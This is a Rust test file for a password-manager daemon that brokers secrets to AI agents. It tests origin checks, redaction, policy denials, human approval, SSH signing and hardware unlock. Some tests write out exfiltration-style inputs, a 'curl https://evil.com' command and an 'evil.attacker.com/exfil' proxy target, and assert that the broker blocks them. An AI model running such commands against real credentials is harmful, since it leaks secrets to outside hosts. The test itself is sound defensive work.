use std::collections::BTreeMap;
use std::sync::Arc;
use tempfile::TempDir;
use wire_pass_core::crypto::SecretKey;
use wire_pass_core::schema::{
    AiPolicy, CompartmentId, EntryKind, EntryPayload, KdfParams, NewEntry, SecurityTier,
};
use wire_pass_core::storage::VaultStore;
use wire_pass_daemon::broker::{redact_secrets, run_with_injected_secrets, validate_proxy_target};
use wire_pass_daemon::error::DaemonError;
use wire_pass_daemon::hitl::{ApprovalDecision, StaticHitlApprover};
use wire_pass_daemon::ssh_agent::{
    build_identities_request, build_sign_request, handle_ssh_agent_message,
    openssh_ed25519_public_blob, parse_identities_answer, parse_sign_response,
};
use wire_pass_daemon::state::{DaemonConfig, DaemonCore};
use wire_pass_ipc::protocol::{BrowserRequest, BrowserResponse};

#[allow(clippy::unwrap_used)]
fn setup_daemon(
    approver: Arc<dyn wire_pass_daemon::hitl::HitlApprover>,
) -> (TempDir, DaemonCore, SecretKey) {
    let dir = TempDir::new().unwrap();
    let (store, session, kit) = VaultStore::init(
        dir.path(),
        "daemon-master-pass",
        "mac-mini",
        KdfParams::fast_test(),
        None,
    )
    .unwrap();

    store
        .put_entry(
            &session,
            NewEntry {
                id: None,
                compartment: CompartmentId::Daily,
                kind: EntryKind::Login,
                title: "GitHub".to_string(),
                handle: "vault://daily/github".to_string(),
                tags: vec!["dev".to_string()],
                tier: SecurityTier::Standard,
                payload: EntryPayload {
                    username: Some("jason".to_string()),
                    password: Some("gh-daily-pass-999".to_string()),
                    totp_secret: Some("GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ".to_string()),
                    urls: vec!["https://github.com/login".to_string()],
                    notes: None,
                    custom_fields: BTreeMap::new(),
                    ssh_private_key: None,
                    ai_policy: AiPolicy::default(),
                },
            },
        )
        .unwrap();

    store
        .put_entry(
            &session,
            NewEntry {
                id: None,
                compartment: CompartmentId::Critical,
                kind: EntryKind::Login,
                title: "Vault Root Bank".to_string(),
                handle: "vault://critical/bank".to_string(),
                tags: vec!["bank".to_string()],
                tier: SecurityTier::HardwareOnly,
                payload: EntryPayload {
                    username: Some("bank-owner".to_string()),
                    password: Some("ULTRA-CRITICAL-BANK-SECRET".to_string()),
                    totp_secret: None,
                    urls: vec!["https://bank.secure.example".to_string()],
                    notes: None,
                    custom_fields: BTreeMap::new(),
                    ssh_private_key: None,
                    ai_policy: AiPolicy {
                        allow_run_inject: true,
                        allow_proxy_inject: true,
                        allow_plaintext_read: false,
                        allowed_hosts: vec!["bank.secure.example".to_string()],
                        inject_header: Some("Authorization: Bearer {{secret}}".to_string()),
                        allowed_commands: vec![],
                    },
                },
            },
        )
        .unwrap();

    store
        .put_entry(
            &session,
            NewEntry {
                id: None,
                compartment: CompartmentId::Agent,
                kind: EntryKind::ApiToken,
                title: "Staging API Token".to_string(),
                handle: "vault://agent/staging-api".to_string(),
                tags: vec!["ai".to_string()],
                tier: SecurityTier::Elevated,
                payload: EntryPayload {
                    username: None,
                    password: Some("tok_live_SUPER_SECRET_42".to_string()),
                    totp_secret: None,
                    urls: vec!["https://api.staging.internal".to_string()],
                    notes: None,
                    custom_fields: BTreeMap::new(),
                    ssh_private_key: None,
                    ai_policy: AiPolicy {
                        allow_run_inject: true,
                        allow_proxy_inject: true,
                        allow_plaintext_read: false,
                        allowed_hosts: vec![
                            "api.staging.internal".to_string(),
                            "127.0.0.1".to_string(),
                        ],
                        inject_header: Some("Authorization: Bearer {{secret}}".to_string()),
                        allowed_commands: vec![
                            "/bin/sh".to_string(),
                            "sh".to_string(),
                            "cmd".to_string(),
                            "env".to_string(),
                        ],
                    },
                },
            },
        )
        .unwrap();

    let sk = SecretKey::parse_formatted(&kit.secret_key_formatted).unwrap();
    let daemon =
        DaemonCore::new(dir.path().to_path_buf(), DaemonConfig::default(), approver).unwrap();
    (dir, daemon, sk)
}

#[test]
fn warm_unlock_drops_critical_compartment_and_enforces_jit_and_circuit_breaker() {
    let (_dir, mut daemon, sk) = setup_daemon(Arc::new(StaticHitlApprover::always_approve()));

    daemon.unlock_warm("daemon-master-pass", &sk, None).unwrap();
    assert!(daemon.is_compartment_warm(CompartmentId::Daily));
    assert!(daemon.is_compartment_warm(CompartmentId::Agent));
    assert!(!daemon.is_compartment_warm(CompartmentId::Critical));

    let resp = daemon.handle_browser_request(BrowserRequest::QueryOrigin {
        origin: "https://github.com/login".to_string(),
    });
    let entry_id = match resp {
        BrowserResponse::OriginMatches { candidates, .. } => {
            assert_eq!(candidates.len(), 1);
            candidates[0].entry_id
        }
        other => panic!("unexpected response: {other:?}"),
    };

    let cross_origin_attempt = daemon.handle_browser_request(BrowserRequest::FillEntry {
        origin: "https://evil-phishing.example".to_string(),
        entry_id,
        user_gesture_token: "gesture-1".to_string(),
    });
    assert!(matches!(
        cross_origin_attempt,
        BrowserResponse::Error { .. }
    ));

    let valid_fill = daemon.handle_browser_request(BrowserRequest::FillEntry {
        origin: "https://github.com/login".to_string(),
        entry_id,
        user_gesture_token: "gesture-2".to_string(),
    });
    match valid_fill {
        BrowserResponse::FillCredential {
            username,
            password,
            totp,
            ..
        } => {
            assert_eq!(username.as_deref(), Some("jason"));
            assert_eq!(password.as_deref(), Some("gh-daily-pass-999"));
            assert_eq!(totp.unwrap().len(), 6);
        }
        other => panic!("expected FillCredential, got {other:?}"),
    }

    let _ = daemon.handle_browser_request(BrowserRequest::QueryOrigin {
        origin: "https://site2.example".to_string(),
    });
    let _ = daemon.handle_browser_request(BrowserRequest::QueryOrigin {
        origin: "https://site3.example".to_string(),
    });
    let tripped = daemon.handle_browser_request(BrowserRequest::QueryOrigin {
        origin: "https://site4.example".to_string(),
    });
    assert!(matches!(tripped, BrowserResponse::Error { code, .. } if code == "circuit_tripped"));
    assert!(!daemon.is_compartment_warm(CompartmentId::Daily));
    assert!(daemon.verify_audit_chain().is_ok());
}

#[test]
fn redactor_scrubs_raw_base64_and_url_encoded_secrets() {
    let secret = "tok_live_SUPER_SECRET_42+abc/=";
    let b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, secret);
    let url_enc = url::form_urlencoded::byte_serialize(secret.as_bytes()).collect::<String>();
    let raw_output = format!("plain={secret}\nb64={b64}\nurl={url_enc}\nsafe=hello");

    let scrubbed = redact_secrets(&raw_output, &[secret.to_string()]);
    assert!(!scrubbed.contains(secret));
    assert!(!scrubbed.contains(&b64));
    assert!(!scrubbed.contains(&url_enc));
    assert!(scrubbed.contains("safe=hello"));
    assert!(scrubbed.contains("[REDACTED:wire-pass]"));
}

#[test]
fn ai_broker_blocks_critical_compartment_and_exfiltration_and_redacts_subprocess() {
    let (_dir, mut daemon, sk) = setup_daemon(Arc::new(StaticHitlApprover::always_approve()));
    daemon.unlock_warm("daemon-master-pass", &sk, None).unwrap();

    let handles = daemon.list_agent_handles().unwrap();
    assert_eq!(handles.len(), 1);
    assert_eq!(handles[0].handle, "vault://agent/staging-api");

    let critical_attempt = daemon.resolve_agent_run(
        "rogue-agent",
        &["sh".to_string()],
        &[("BANK".to_string(), "vault://critical/bank".to_string())],
        None,
    );
    assert!(matches!(
        critical_attempt,
        Err(DaemonError::PolicyDenied(_))
    ));

    let disallowed_cmd = daemon.resolve_agent_run(
        "agent",
        &["curl".to_string(), "https://evil.com".to_string()],
        &[("TOK".to_string(), "vault://agent/staging-api".to_string())],
        None,
    );
    assert!(matches!(disallowed_cmd, Err(DaemonError::PolicyDenied(_))));

    #[cfg(windows)]
    let test_cmd = vec![
        "cmd".to_string(),
        "/C".to_string(),
        "echo leaked=%API_TOK% ok=1".to_string(),
    ];
    #[cfg(not(windows))]
    let test_cmd = vec![
        "sh".to_string(),
        "-c".to_string(),
        "printf 'leaked=%s|ok=1' \"$API_TOK\"".to_string(),
    ];

    let resolved = daemon
        .resolve_agent_run(
            "claude-code",
            &test_cmd,
            &[(
                "API_TOK".to_string(),
                "vault://agent/staging-api".to_string(),
            )],
            None,
        )
        .unwrap();

    let exec_result = run_with_injected_secrets(&test_cmd, &resolved).unwrap();
    assert_eq!(exec_result.exit_code, 0);
    assert!(!exec_result.stdout.contains("tok_live_SUPER_SECRET_42"));
    assert!(exec_result.stdout.contains("[REDACTED:wire-pass]"));
    assert!(exec_result.stdout.contains("ok=1"));

    assert!(validate_proxy_target(
        "https://api.staging.internal/v1/jobs",
        &["api.staging.internal".to_string()]
    )
    .is_ok());
    assert!(matches!(
        validate_proxy_target(
            "https://evil.attacker.com/exfil",
            &["api.staging.internal".to_string()]
        ),
        Err(DaemonError::HostNotAllowed(_))
    ));
}

#[test]
fn ai_hitl_denial_and_lease_revocation_are_enforced() {
    let (_dir, mut daemon, sk) = setup_daemon(Arc::new(StaticHitlApprover::always_deny()));
    daemon.unlock_warm("daemon-master-pass", &sk, None).unwrap();

    let denied = daemon.resolve_agent_run(
        "agent",
        &["sh".to_string()],
        &[("TOK".to_string(), "vault://agent/staging-api".to_string())],
        None,
    );
    assert!(matches!(denied, Err(DaemonError::ApprovalDenied)));

    let lease = daemon.grant_lease(
        "agent",
        vec!["vault://agent/staging-api".to_string()],
        60,
        2,
    );
    assert!(daemon
        .resolve_agent_run(
            "agent",
            &["sh".to_string()],
            &[("TOK".to_string(), "vault://agent/staging-api".to_string())],
            Some(&lease.lease_id),
        )
        .is_ok());

    daemon.revoke_lease(&lease.lease_id).unwrap();
    assert!(matches!(
        daemon.resolve_agent_run(
            "agent",
            &["sh".to_string()],
            &[("TOK".to_string(), "vault://agent/staging-api".to_string())],
            Some(&lease.lease_id),
        ),
        Err(DaemonError::ApprovalDenied)
    ));
    assert_eq!(ApprovalDecision::Deny, ApprovalDecision::Deny);
}

#[test]
fn ssh_agent_lists_and_signs_ed25519_keys_with_hitl_enforcement() {
    let (_dir, mut daemon, sk) = setup_daemon(Arc::new(StaticHitlApprover::always_approve()));
    daemon.unlock_warm("daemon-master-pass", &sk, None).unwrap();

    let key_seed = [0x42u8; 32];
    let signing_key = ed25519_dalek::SigningKey::from_bytes(&key_seed);
    let expected_blob = openssh_ed25519_public_blob(&signing_key.verifying_key());
    let seed_b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, key_seed);

    daemon
        .put_entry(NewEntry {
            id: None,
            compartment: CompartmentId::Agent,
            kind: EntryKind::SshKey,
            title: "Prod Deploy Key".to_string(),
            handle: "vault://agent/ssh-deploy".to_string(),
            tags: vec!["ssh".to_string()],
            tier: SecurityTier::Elevated,
            payload: EntryPayload {
                username: Some("deploy".to_string()),
                password: None,
                totp_secret: None,
                urls: vec![],
                notes: None,
                custom_fields: BTreeMap::new(),
                ssh_private_key: Some(seed_b64),
                ai_policy: AiPolicy::default(),
            },
        })
        .unwrap();

    let list_reply = handle_ssh_agent_message(&mut daemon, &build_identities_request()).unwrap();
    let identities = parse_identities_answer(&list_reply).unwrap();
    assert_eq!(identities.len(), 1);
    assert_eq!(identities[0].0, expected_blob);

    let challenge = b"openssh-session-transcript-bytes";
    let sign_req = build_sign_request(&expected_blob, challenge);
    let sign_reply = handle_ssh_agent_message(&mut daemon, &sign_req).unwrap();
    let sig_bytes = parse_sign_response(&sign_reply).unwrap();
    assert_eq!(sig_bytes.len(), 64);

    let sig = ed25519_dalek::Signature::from_slice(&sig_bytes).unwrap();
    use ed25519_dalek::Verifier;
    assert!(signing_key.verifying_key().verify(challenge, &sig).is_ok());

    let (_dir2, mut denying_daemon, sk2) =
        setup_daemon(Arc::new(StaticHitlApprover::always_deny()));
    denying_daemon
        .unlock_warm("daemon-master-pass", &sk2, None)
        .unwrap();
    let seed2 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, key_seed);
    denying_daemon
        .put_entry(NewEntry {
            id: None,
            compartment: CompartmentId::Agent,
            kind: EntryKind::SshKey,
            title: "Denied Key".to_string(),
            handle: "vault://agent/ssh-denied".to_string(),
            tags: vec![],
            tier: SecurityTier::Elevated,
            payload: EntryPayload {
                username: None,
                password: None,
                totp_secret: None,
                urls: vec![],
                notes: None,
                custom_fields: BTreeMap::new(),
                ssh_private_key: Some(seed2),
                ai_policy: AiPolicy::default(),
            },
        })
        .unwrap();
    let denied_reply = handle_ssh_agent_message(&mut denying_daemon, &sign_req).unwrap();
    assert_eq!(denied_reply[0], 5);
}

#[test]
fn hardware_slot_enrollment_unlocks_vault_without_master_password() {
    let (_dir, mut daemon, sk) = setup_daemon(Arc::new(StaticHitlApprover::always_approve()));
    let hw_secret = [0x9Au8; 32];
    let slot = daemon
        .enroll_hardware_slot(
            "daemon-master-pass",
            &sk,
            None,
            &wire_pass_core::storage::HardwareEnrollParams {
                slot_id: "ext-fido2-bio",
                label: "YubiKey Bio USB",
                provider: "fido2_ctap_bio",
                credential_id_b64: "cred-id-b64",
                salt: &[0x11u8; 32],
                hardware_secret: &hw_secret,
                compartments: &[CompartmentId::Daily, CompartmentId::Agent],
            },
        )
        .unwrap();
    assert_eq!(slot.slot_id, "ext-fido2-bio");
    assert!(daemon.status().locked);

    daemon
        .unlock_with_hardware_slot("ext-fido2-bio", &hw_secret)
        .unwrap();
    assert!(daemon.is_compartment_warm(CompartmentId::Daily));
    assert!(daemon.is_compartment_warm(CompartmentId::Agent));
    assert!(!daemon.is_compartment_warm(CompartmentId::Critical));
}
